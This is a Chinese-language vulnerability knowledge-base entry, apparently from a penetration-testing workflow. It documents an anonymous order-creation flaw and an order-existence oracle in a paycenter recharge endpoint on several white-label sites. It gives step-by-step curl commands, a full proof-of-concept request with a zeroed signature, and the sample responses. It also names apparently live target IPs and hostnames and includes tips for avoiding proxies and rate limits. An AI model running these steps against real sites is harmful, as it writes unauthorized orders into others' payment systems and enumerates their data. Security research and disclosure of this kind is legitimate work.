# paycenter-payment /pay/paysubmit/{siteCode}：零凭据建单（校验顺序错误）+ 订单存在性 oracle

> 原始 vuln_class：business-logic。归到「非预期写操作」：本应受登录与签名双重保护的状态变更接口，
> 在完全匿名条件下就完成了订单落库（鉴权/验签被后置到落库之后）。

## 一、结论先行（这条能给你什么）

1. **写副作用坐实**：零凭据（无账号 / 无 Cookie / token 头整字段不发送）、`sign` 置 32 个 0，
   `GET /pay/paysubmit/{siteCode}?<合法格式 query>` 仍 **HTTP 200 并回吐 `data.orderNo`** 与
   `/pay/form/{siteCode}/{orderNo}` 链接，`createTime` 单调递增，每发都是新单号 ⇒ **每发创建一条真实订单记录**。
2. **校验顺序错误**：响应体一边说「登录已过期(314042)」，一边已经把订单建好并返回单号。
   ⇒ 落库发生在 **登录校验之前**，也发生在 **签名校验之前**。
3. **签名值完全不参与这一档判定**：合法签名 / 字母序 md5 / 32 个 0 / 删 signKey / 改 amount 不重签，
   五档响应逐字节同构，且各自回新 orderNo。只有「完全删除 sign」才换档（312032），**但仍回 orderNo**。
   ⇒ 失败点在身份门，而建单已经完成。
   > 注意：一旦 `tk` 能解出真实会话（持会员身份），sign 就会被真校验（改 amount 不重签 → 314014），
   > 即「签名确实覆盖金额、但密钥泄露可自造」——那是同入口的另一根因，见第二节末与 kb#13848。
4. **订单存在性 oracle**：`GET /pay/form/{siteCode}/{orderNo}` 二值分叉——
   真实单 `200 / ~21.9KB`「Recharge Details / 充值详情」模板，伪单 `200 / 84B` 纯文本 expired。
5. **口径边界**：失败态 form 页 `payTypeValue / payChannelValue / orderNoValue` 全空、`errorDetails` 恒 314042
   ⇒ **不泄露金额、支付通道、用户 PII**；未取得任何会员会话；未上分、未出款、未触发回调、未改变既有订单状态。故定 medium。

## 二、实例登记（同族白标站判据随站微变，先对表）

| 维度 | 实例 A：siteCode 1386 | 实例 B：siteCode 2530 | 实例 C：siteCode 30086 |
|---|---|---|---|
| 入口 | `https://146.103.79.17`，Host `a13g05s9.gbhhdjsym071508.cc` | `https://9ckf155777-bggfe2ezcmgghdgj.a02.azurefd.net`；并列网关 `95vh138434-hwchcfcha7emc4b6` / `lnmz335233-aegeapffewd8dycd` `.a02.azurefd.net` | `https://hngfhnfg.bghbg.com`；并列 `/dragon/phoenix/30086`；6 个 api_domain 均挂载 |
| 头族 | siteCode / currency:CNY / language:zh / platformType:5 | 同 | siteCode:30086 / **currency:USDT** / language:zh / platformType:5 |
| 无 query 基线 | 200 / 22037B，中文「充值请求关键数据错误」 | 200 / 22037B，英文「Error Details: The key data of the recharge request is wrong...」 | 200 / 22037B（312032 文案） |
| 阴性对照（随机 action） | 404 Spring JSON | 404 / 109B + `x-env-paycenter-main: 0` | 404 / **106B** `{"status":404,"error":"Not Found","path":"/pay/zzqneg566x"}` + `x-env-paycenter-main: 0` |
| 建单响应 | 200 / **587B**，`data.code=314042` | 200 / **637B**（多 `payAddress`），`data.code=314042` | 200 / **589B**，`data.code=314042`「Login has expired, please log in and recharge」 |
| form 页真实单 | 200 / **21925B** | 200 / **21941B**「Recharge Details」 | 200 / **21941B**「Recharge Details」 |
| form 页伪单 | 200 / **84B** expired | 200 / **84B** expired | 200 / **84B** "The payment page request has expired" |
| oracle 时效窗 | t+0/+0.5s/+1.0s 均 21925B，**长期可复读** | t+0…+8s 均 21941B，**约 +30s/+65s 转 84B**（窗口 10–30s） | t+0/+0.4s 均 21941B，**t+15s 起转 84B**（窗口约 15s） |
| 跨网关 | 单网关 | **三网关共享同一订单表**：A 网关建单，B 网关读到 21941B | 6 个 api_domain 均挂载同一入口（订单表同源） |
| 公共响应头 | `x-env-paycenter-main: 0`、`x-env-go-biz-member-center-v2-internal: 0` | 同 | 同 |
| 签名面 | 无会话时 sign 值不被校验 | 同 | 同；但持会员会话时 sign 被真校验（314014），见 kb#13848 |

> **判据字节数不要抄死**：白标站模板长度随构建/语言变化（587 / 637 / 589、21925 vs 21941）。
> 稳定判据是「业务 JSON 回吐 orderNo 且 createTime 递增」+「form 页大模板 vs 84B expired 的二值分叉」。

## 三、前置条件

- **必须直连**：`curl --noproxy '*'` 或 `requests.Session().trust_env = False`（平台代理会改写响应、制造 404/502 假阴性）。
- 请求头固定头族：`siteCode / currency / language: zh / platformType: 5`；vhost 型目标再带 `Host: <主站域名>`。
  **`currency` 按站点填**（1386/2530 用 CNY，30086 用 USDT；错币种常回 410099）。
- 无需任何账号、Cookie；`token` 头**整字段不发送**。
- 无需真实 `signKey` 或有效签名（`sign` 填 32 个 0 亦可）。
- query 只需「字段名齐全、格式合法」，值不受校验：
  `username` / `amount` / `paytype` / `payplatformid` / `merchCode` / `time` / `currencyCode` / `siteCode` / `source` /
  `version` / `pnt` / `mr` / `tk` / `fp` / `xDevice` / `ld` / `rn` / `payEntryId` / `cut` / `webUrl` / `signKey` /
  `webVersion` / `channelType` / `sign`。
  **唯一强依赖是 `tk` 必须非空**（它只是登录态检索键，任意 uuid4 或匿名派生 guest token 均可）。
- 串行 ≥1.0s（30086 实例建议 2.3–2.8s），避免触发限速，并便于对齐 `createTime` 递增。

## 四、复现步骤（逐发，字节级判据）

```
SC=<siteCode> ; BASE=https://<paycenter-host> ; CUR=<CNY|USDT>
HDR=(-H "siteCode: $SC" -H "currency: $CUR" -H "language: zh" -H "platformType: 5")
# vhost 型再加 -H "Host: <主站域名>"
```

### Step 0 形态基线（先证明入口真实挂载）

```bash
# 0a 无 query：静态模板页
curl -sk --noproxy '*' "$BASE/pay/paysubmit/$SC" "${HDR[@]}" -o pay_base.html -w '%{http_code} %{size_download}\n'
# → 200 / ~22037B text/html，内联 const data 全空串，errorDetails=「充值请求关键数据错误」/「The key data ... is wrong」(312032)

# 0b 随机 action：证明"未挂载"判据可靠（排除 SPA 通配 200）
curl -sk --noproxy '*' "$BASE/pay/qaRnd7b3f9" "${HDR[@]}" -w '\n%{http_code} %{size_download}\n'
# → 404 / ~106–109B Spring JSON {"status":404,"error":"Not Found","path":"/pay/qaRnd7b3f9"} + 响应头 x-env-paycenter-main: 0

# 0c /pay/form/<sc> 无 orderNo → 404 / ~105B 同类 Spring JSON（路径形态确认）
```

### Step 1 核心 PoC：零凭据 + sign 全 0 也建单

```http
GET /pay/paysubmit/<siteCode>?username=<任意>&amount=0.01&paytype=<渠道paytype>&payplatformid=<渠道id>&merchCode=<merchCode>
  &time=<unix秒>&currencyCode=<CNY|USDT>&siteCode=<n>&source=web&version=5&pnt=NORMAL&mr=0
  &tk=<任意uuid4>&fp=<任意>&xDevice=0-1&ld=<任意>&rn=12345678&payEntryId=103003000&cut=1
  &webUrl=<主站域>&signKey=<signKey末4位或任意>&webVersion=<ms>&channelType=
  &sign=00000000000000000000000000000000 HTTP/1.1
Host: <主站域名>
siteCode: <n>
currency: <CNY|USDT>
language: zh
platformType: 5
```

响应（实例 B，637B）：

```json
{"code":0,"msg":"Login has expired, please log in and recharge (error code: 314042)",
 "data":{"code":"314042","success":true,"type":"URL",
  "data":"https://<host>/pay/form/2530/1794528338pvekL1AgqBEbhTKr",
  "orderNo":"1794528338pvekL1AgqBEbhTKr","createTime":1794528338,
  "autoQueryOrder":false,"internalJump":true,"payChannel":"","balance":""},"success":true}
```

响应（实例 C siteCode 30086，589B，currency USDT）：

```json
{"code":0,"data":{"code":"314042","msg":"Login has expired, please log in and recharge",
 "orderNo":"1794961347z13gQqPKZaDQMUGy","createTime":1794961347,"success":true}}
```

> **陷阱**：外层 `code:0` + `success:true` 是业务信封，真正结论看 `data.code`（314042）**和** `data.orderNo`。
> 只看外层 `code==0` 会误判成"建单成功/已入账"；只看 314042 会误判成"没建单"——两边都错。

连续两发（换 `payplatformid`/`merchCode`/`tk`）⇒ 单号与 `createTime` 单调递增（实例 B：
`1794528338pvekL1AgqBEbhTKr` → `1794528367Ekwqag86LgLkGqhB` → 95vh 网关 `1794528477oi7jiXLiQkZTWE00`），
证明不是缓存/固定回显，而是每次真实 INSERT。

### Step 2 决定性侧证：记录真的落库 + 存在性 oracle

```bash
# 紧接 Step 1（同一秒内；2530 实例窗口约 10–30s，30086 约 15s，必须背靠背）
curl -sk --noproxy '*' "$BASE/pay/form/$SC/<刚拿到的orderNo>" "${HDR[@]}" -o form_real.html -w '%{http_code} %{size_download}\n'
```

| 请求 | 响应 | 含义 |
|---|---|---|
| `/pay/form/<sc>/<真实orderNo>`（即时） | `200 / ~21.9KB`「Recharge Details / 充值详情」模板，`payTypeValue/payChannelValue/orderNoValue` 全空，`errorDetails` 含 314042 | **该 orderNo 服务端真实存在** |
| 同单复读 | 实例 A：t+0/+0.5s/+1.0s 均大模板；实例 B：t+0/+0.3s/+3s/+8s 均 21941B；实例 C：t+0/+0.4s 均 21941B | 非一次性（B/C 有时效窗） |
| 复读更晚（B t+30s/+65s，C t+15s） | `200 / 84B` expired | **不是伪单，是过期**——别误判 oracle 失效 |
| 末位改一位 / 截断成 10 位 | `200 / 84B` `The payment page request has expired, please return to the recharge page to recharge` | 伪单/失效单 |
| 跨网关读同一单（实例 B） | 创建网关 95vh 与 9ckf 均 `200 / 21941B` | **多网关共享同一订单表**（platform-level） |

⇒ **大模板 vs 84B 二值分叉 = 零凭据订单存在性 oracle**，可用于确认任意 orderNo 是否存在（B/C 需在窗口内查）。

### Step 3 单变量矩阵（证明零凭据档下 sign 值不被校验，实例 A 完整做过）

| 变体 | 响应 | orderNo |
|---|---|---|
| `sign=<合法签名>` | 200 / 587B，`data.code=314042` | 新单号 |
| `sign=<字母序 md5>` | 逐字节同构 | 新单号 |
| `sign=00000000000000000000000000000000` | 逐字节同构 | 新单号 |
| 删除 `signKey`（保留 `sign`） | 逐字节同构 | 新单号 |
| `amount` 改大不重签 | 逐字节同构 | 新单号 |
| **完全删除 `sign`** | 200 / 635B，`data.code=312032`「支付关键数据为空」 | **仍回新单号** |
| **删除 `tk`** | 500 `{"code":500,"msg":"User token retrieval validation failed..."}` | 无 |
| **tk 能解出真实会员会话 + sign=32 个 0** | `data.code=314014`「Parameter signature verification failed」 | 验签层被挡（见 kb#13848） |

⇒ 匿名档服务端只检查 `sign` 的**字段存在性**，不比对值；`tk` 只作登录态检索键。
一旦 `tk` 命中真实会话，sign 会被真校验（证明签名真实覆盖 amount，而密钥可自造）。

## 五、判据表（同族 paycenter 白标站通用）

| 回显 | 语义 |
|---|---|
| `200 / ~22KB` HTML，errorDetails=充值请求关键数据错误 / The key data ... is wrong | 入口已命中、缺关键数据（312032） |
| `404 / ~105–109B` Spring JSON + `x-env-paycenter-main:0` | 该 action 未挂载（阴性对照） |
| `200 / ~587–637B`，`data.code=314042` + `data.orderNo` 非空 | **身份门失败但订单已落库**（本条核心） |
| `200 / ~635B`，`data.code=312032` | 缺 `sign` 等关键数据，**仍已落库** |
| `500 User token retrieval validation failed` | `tk` 缺失/为空，未进入建单 |
| `data.code=314014` 参数签名校验失败 | `tk` 已解出会话，进入真实验签档（另一根因，见 kb#13848） |
| `data.code=314010` Merchant data is empty | 已越过登录+验签，仅商户配置为空（无法产出可支付单） |
| `/pay/form/...` 200 / ~21.9KB | orderNo 真实存在（注意 B/C 有 10–30s 窗） |
| `/pay/form/...` 200 / 84B expired | orderNo 不存在、已过期或非本系统签发 |

## 六、影响边界（照抄口径，别放大）

- **成立**：完全匿名者只需一个合法格式 query，即可在充值订单表内每发创建一条真实订单记录；
  服务端在登录校验与签名校验之前完成落库，并回吐 orderNo 与可外部访问的订单详情页 URL；
  `/pay/form/{siteCode}/{orderNo}` 构成零凭据订单存在性 oracle（实例 B 跨网关可读）。
- **未成立/未证明**：失败态 form 页不泄露订单金额 / 支付通道 / 用户 PII（实例 B 全页键集扫描未见
  amount/money/username/mobile/phone/email/account/cardNo；实例 C 同）；未取得任何会员真实会话时
  314042 恒挡在验签之前；未上分、未出款、未触发回调、未改变任何既有订单状态。
- **定 medium 而非 high**：真实写副作用 + 可枚举 oracle 已坐实，但取不到他人数据、无法兑换资金；
  失败态订单是否被下游对账/风控消费者采信尚未验证（若被采信可升 high）。

## 七、证伪条件

1. 带 query 的 paysubmit 不再返回 `orderNo` / `/pay/form` 链接 → 建单副作用不成立。
2. `/pay/form/{sc}/<刚生成的 orderNo>` 即时读就回 84B expired → "记录真实落库"不成立。
3. 篡改一位的 orderNo 也回大模板 → 二值 oracle 失效。
4. **匿名** `sign` 置 32 个 0 后变成 314014 → 该站身份门在验签之后，"零凭据也建单"不成立
   （注意：持真实会员会话时 314014 是**正常**验签结果，不构成反证，见 kb#13848）。

## 八、失败时的常见原因（排障顺序）

1. **走了本机/平台代理** → 200 被改写成 403/404/502；一律 `curl --noproxy '*'` / `trust_env=False`。
2. **Host 头没带或带错**（vhost 型目标）→ 落到默认 vhost，404 或别的站点模板。
3. **打无段形态** `GET|POST /pay/paysubmit` → 404 Spring 错误体；真实形态必须带 `/{siteCode}` 段。
4. **`tk` 为空或整字段删除** → `500 User token retrieval validation failed`，建单不发生；`tk` 任意 UUID 即可。
5. **`sign` 整字段删除** → 落到 312032 档（虽仍回 orderNo，但易误判成"没成功"）；复现核心档就留一个 32 位 `sign`。
6. **`currency` 与站点不符** → 410099 或模板落空；1386/2530 用 CNY，30086 用 USDT。
7. **用 `Accept: text/html` 打业务档** → 406 Whitelabel 白页，被误判成路由不存在；用 `Accept: */*`（curl 默认）。
8. **只看外层 `code:0` 判成功** → 误报"已建单成功/已入账"；只看 `data.code=314042` 判失败 → 漏掉 orderNo。
9. **instance B/C 隔太久才去读 form 页** → 真实单也会变 84B，误判成"没落库"；建单与读单要 ≤10s 内背靠背。
10. **拿 form 页大模板当"订单可支付"** → 页面内 payTypeValue/payChannelValue/orderNoValue 全空，只是失败态详情；不要跟进支付。
11. **请求太快** → 部分站有 WAF 限速，串行 ≥1.0s（30086 建议 2.3–2.8s）更稳。

## 九、与既有条目的关系（去重说明）

- `kb#27397`（同族 /pay/paysubmit 门序测绘，task#154）：同样记录"失败体回吐 orderNo 槽位"，但结论是
  **"零凭据不可建单 / orderNo 只是槽位非订单"**。本条在 1386 / 2530 / 30086 三个实例上用 **form 页大模板 vs 84B
  二值分叉 + 同单重复读** 推翻了这一保守口径，区别在于这些站点的失败态 form 页会返回完整详情模板。
- `kb#781`（同一入口的签名 URL 重放）需要真实会员 token，且实测"改 amount → 314014"；本条是
  **完全零凭据、连 sign 值都不校验**的更低一档，且证明建单早于验签；两者互补。
- `kb#13848`（同入口签名完整性失效）：**同一入口的另一根因**——signKey 明文可读 + 算法在前端 JS，
  持会员会话可自签并被受理（314014/314010 门位可精确定位）。不是重复条目，不要合并。
  实例 C（30086）两半同时被测到：零凭据档 → 314042 + 新 orderNo；会员档 → 自签越过验签但止于 314010（商户配置为空）。
- `kb#772`（/hall/api 系列）同属该站群但为 Go 微服务读接口，与 paycenter 建单叶无关。

## 十、留存证据

```
# 实例 A（task#245）
/root/artex/data/tasks/245/i124513/
  pay_base.html 22037B / p7.jsonl / p2.jsonl / p3.jsonl
  p7_create_amt100.txt 587B / p7_form_amt100.txt 21925B / p7_form_mut_GabuRa.txt 84B / probe7.py
# 实例 B（task#248，siteCode 2530）
/root/artex/data/tasks/248/i125728/
  p1.body p2.body p3.body        3 发建单响应各 637B（orderNo/createTime 递增）
  form_real1.html                21941B「Recharge Details」
  f2_a~f2_d.html                 同单复读 21941B（t+0/+0.3s/+3s/+8s）
  f2_e.html f2_f.html f3_late.html  84B（+30s/+65s 过期）
  form_mut.body form_trunc.body  84B（末位改一位 / 截断）
  f3_95.html f3_9ckf.html        跨网关读同一单均 21941B
  neg.body 109B / base_*.html 22037B（三网关基线）
# 实例 C（task#1 / i566，siteCode 30086）
/opt/artex/data/tasks/1/i566/
  零凭据建单 589B（orderNo=1794961347z13gQqPKZaDQMUGy，createTime 单调递增）
  form 21941B（t+0 / t+0.4s）、84B（t+15s / 末位改一位）
  阴性对照 404/106B + x-env-paycenter-main: 0；无 query 基线 200/22037B
```